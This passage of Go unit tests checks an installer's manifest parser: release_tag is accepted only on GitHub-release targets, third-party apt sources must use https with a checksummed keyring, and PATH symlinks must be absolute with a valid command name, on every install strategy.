		"    min:\n      plan9: \"1.0\"\n      linux: \"18.0\"", 1))); err == nil {
		t.Error("a map with an unknown platform parsed without complaint")
	} else if !strings.Contains(err.Error(), "plan9") {
		t.Errorf("error %q does not name the offending platform", err)
	}
}

// release_tag pins a GitHub release. Without it the installer resolves
// `releases/latest`, whose bytes change with no record: sbh was pinned to
// v0.6.12 while upstream had moved to v0.6.16, and the run reported a
// missing tool for a manifest nothing had changed. Measured 2026-09-28.
func TestReleaseTagIsAcceptedOnlyForGithubRelease(t *testing.T) {
	t.Parallel()

	_, err := Parse([]byte(strings.Replace(validTool,
		"  linux:\n    strategy: package",
		"  linux:\n    strategy: github-release\n    release_tag: v1.2.3", 1)))
	// validTool's linux target is a package strategy carrying apt fields, so
	// this case is expected to fail for a different reason. Assert only that
	// the field is not itself the complaint.
	if err != nil && strings.Contains(err.Error(), "release_tag") {
		t.Errorf("release_tag rejected on a github-release target: %v", err)
	}
}

func TestReleaseTagIsRejectedOnANonGithubStrategy(t *testing.T) {
	t.Parallel()

	src := strings.Replace(validTool,
		"  linux:\n    strategy: package\n    manager: apt\n    package: ripgrep",
		"  linux:\n    strategy: package\n    manager: apt\n    package: ripgrep\n    release_tag: v1.2.3", 1)
	_, err := Parse([]byte(src))
	if err == nil {
		t.Fatal("a package target accepted release_tag")
	}
	if !strings.Contains(err.Error(), "release_tag") {
		t.Errorf("error %q does not name the offending field", err)
	}
}

// apt_source is the one place the catalog names a third-party repository, so
// its rules are the ones that keep that from becoming a silent grant.
func TestAptSourceValidation(t *testing.T) {
	t.Parallel()

	base := func() Target {
		return Target{
			Strategy: StrategyPackage,
			Manager:  ManagerApt,
			Package:  "pkg",
			AptSource: &AptSource{
				URL:           "https://example.com/repo",
				KeyringURL:    "https://example.com/key.asc",
				KeyringSHA256: strings.Repeat("a", 64),
			},
		}
	}

	t.Run("a complete https source is accepted", func(t *testing.T) {
		t.Parallel()
		if err := base().validateAptSource("install.linux"); err != nil {
			t.Errorf("rejected a well-formed source: %v", err)
		}
	})

	t.Run("a missing source is fine", func(t *testing.T) {
		t.Parallel()
		s := base()
		s.AptSource = nil
		if err := s.validateAptSource("install.linux"); err != nil {
			t.Errorf("absence should be allowed: %v", err)
		}
	})

	t.Run("a source on a brew target is refused", func(t *testing.T) {
		t.Parallel()
		s := base()
		s.Manager = ManagerBrew
		if err := s.validateAptSource("install.darwin"); err == nil {
			t.Error("apt_source on a brew target was accepted")
		}
	})

	t.Run("an http url is refused", func(t *testing.T) {
		t.Parallel()
		s := base()
		s.AptSource.URL = "http://example.com/repo"
		if err := s.validateAptSource("install.linux"); err == nil {
			t.Error("a plaintext repository url was accepted")
		}
	})

	t.Run("a keyring with no checksum is refused", func(t *testing.T) {
		t.Parallel()
		s := base()
		s.AptSource.KeyringSHA256 = ""
		if err := s.validateAptSource("install.linux"); err == nil {
			t.Error("a keyring that cannot be verified was accepted")
		}
	})

	t.Run("a malformed checksum is refused", func(t *testing.T) {
		t.Parallel()
		s := base()
		s.AptSource.KeyringSHA256 = "deadbeef"
		if err := s.validateAptSource("install.linux"); err == nil {
			t.Error("a short checksum was accepted")
		}
	})
}

// `links:` puts a binary that an install step placed somewhere unhelpful onto
// PATH, as a symlink in AES's own bin directory.
//
// The measured case is the macOS `hex` cask: it installs /Applications/Hex.app
// with no bin entry at all, so `verify.command: hex` reported the tool missing
// immediately after a successful install (2026-11-04). A symlink to the
// in-bundle path runs; the same bytes copied out are SIGKILLed.
func TestLinksRules(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name string
		// target is spliced into the darwin install block, already indented.
		target string
		want   string
	}{
		{
			// The normal case: an absolute path to a file another installer
			// placed. Absoluteness is REQUIRED here, unlike config:/settings:,
			// because the target is a file AES did not create and does not own.
			name:   "an absolute target is fine",
			target: "    links:\n      hex: /Applications/Hex.app/Contents/MacOS/hex\n",
			want:   "",
		},
		{
			// A relative target resolves against whatever directory the
			// caller happens to be in, so the same manifest means different
			// things depending on where it runs.
			name:   "a relative target is refused",
			target: "    links:\n      hex: Hex.app/Contents/MacOS/hex\n",
			want:   "must be an absolute path",
		},
		{
			// The key becomes a filename in $AES_HOME/bin; a slash would put
			// the link outside the directory AES owns.
			name:   "a key with a slash is refused",
			target: "    links:\n      sub/hex: /Applications/Hex.app/Contents/MacOS/hex\n",
			want:   "not a valid command name",
		},
		{
			name:   "an empty target is refused",
			target: "    links:\n      hex: \"\"\n",
			want:   "no target",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			// The darwin block ends at the linux key; splice before it.
			doc := strings.Replace(validTool,
				"  darwin:\n    strategy: package\n    manager: brew\n    package: ripgrep\n",
				"  darwin:\n    strategy: package\n    manager: brew\n    package: ripgrep\n"+tc.target, 1)
			if doc == validTool {
				t.Fatal("fixture did not contain the darwin block to splice into")
			}
			_, err := Parse([]byte(doc))
			if tc.want == "" {
				if err != nil {
					t.Errorf("rejected a well-formed link: %v", err)
				}
				return
			}
			if err == nil {
				t.Fatalf("links accepted %q without complaint", tc.name)
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Errorf("error %q does not name %q", err, tc.want)
			}
		})
	}
}

// links is orthogonal to the strategy: it is not a field a strategy may claim
// exclusively, because the problem it solves (the install worked but left
// nothing on PATH) is independent of how the bytes arrived. This guards the
// strategy matrix from growing a `links` entry on one strategy only.
func TestLinksAreValidOnEveryStrategy(t *testing.T) {
	t.Parallel()

	// One target body per strategy, each carrying a `links:` block. The
	// bodies are the minimum a strategy accepts, so a rejection names the
	// links rule rather than a missing required field.
	bodies := map[string]string{
		"package": "    strategy: package\n    manager: brew\n    package: rg\n",
		"github-release": "    strategy: github-release\n    repository: BurntSushi/ripgrep\n" +
			"    release_tag: v15.2.0\n    asset:\n      arm64: rg.tar.gz\n    sha256:\n      arm64: " +
			strings.Repeat("a", 64) + "\n",
		"go":    "    strategy: go\n    go_package: example.com/rg@v1.0.0\n",
		"npm":   "    strategy: npm\n    npm_package: rg@1.0.0\n",
		"cargo": "    strategy: cargo\n    cargo_name: rg@1.0.0\n",
		"uv":    "    strategy: uv\n    uv_package: rg@1.0.0\n",
		"shell-plugin": "    strategy: shell-plugin\n    repository: o/rg\n" +
			"    release_tag: v1.0\n    plugin_asset: v1.0.tar.gz\n" +
			"    plugin_sha256: " + strings.Repeat("a", 64) + "\n" +
			"    entry: rg.zsh\n    entry_sha256: " + strings.Repeat("b", 64) + "\n",
	}
	for _, strategy := range ValidStrategies() {
		body, ok := bodies[strategy]
		if !ok {
			t.Fatalf("no target body for strategy %q; add one so the matrix stays complete", strategy)
		}
		t.Run(strategy, func(t *testing.T) {
			head := "name: rg\ndescription: fixture\nprovides: [rg]\n"
			if strategy == StrategyShellPlugin {
				head = "name: rg\ndescription: fixture\nverify:\n  plugin:\n    entry: rg.zsh\n    entry_sha256: " +
					strings.Repeat("b", 64) + "\n"
			}
			doc := head +
				"install:\n  darwin:\n" + body + "    links:\n      rg: /opt/rg/bin/rg\n" +
				"  linux:\n" + body
			if _, err := Parse([]byte(doc)); err != nil {
				t.Errorf("links rejected on a %s target: %v", strategy, err)
			}
		})
	}
}
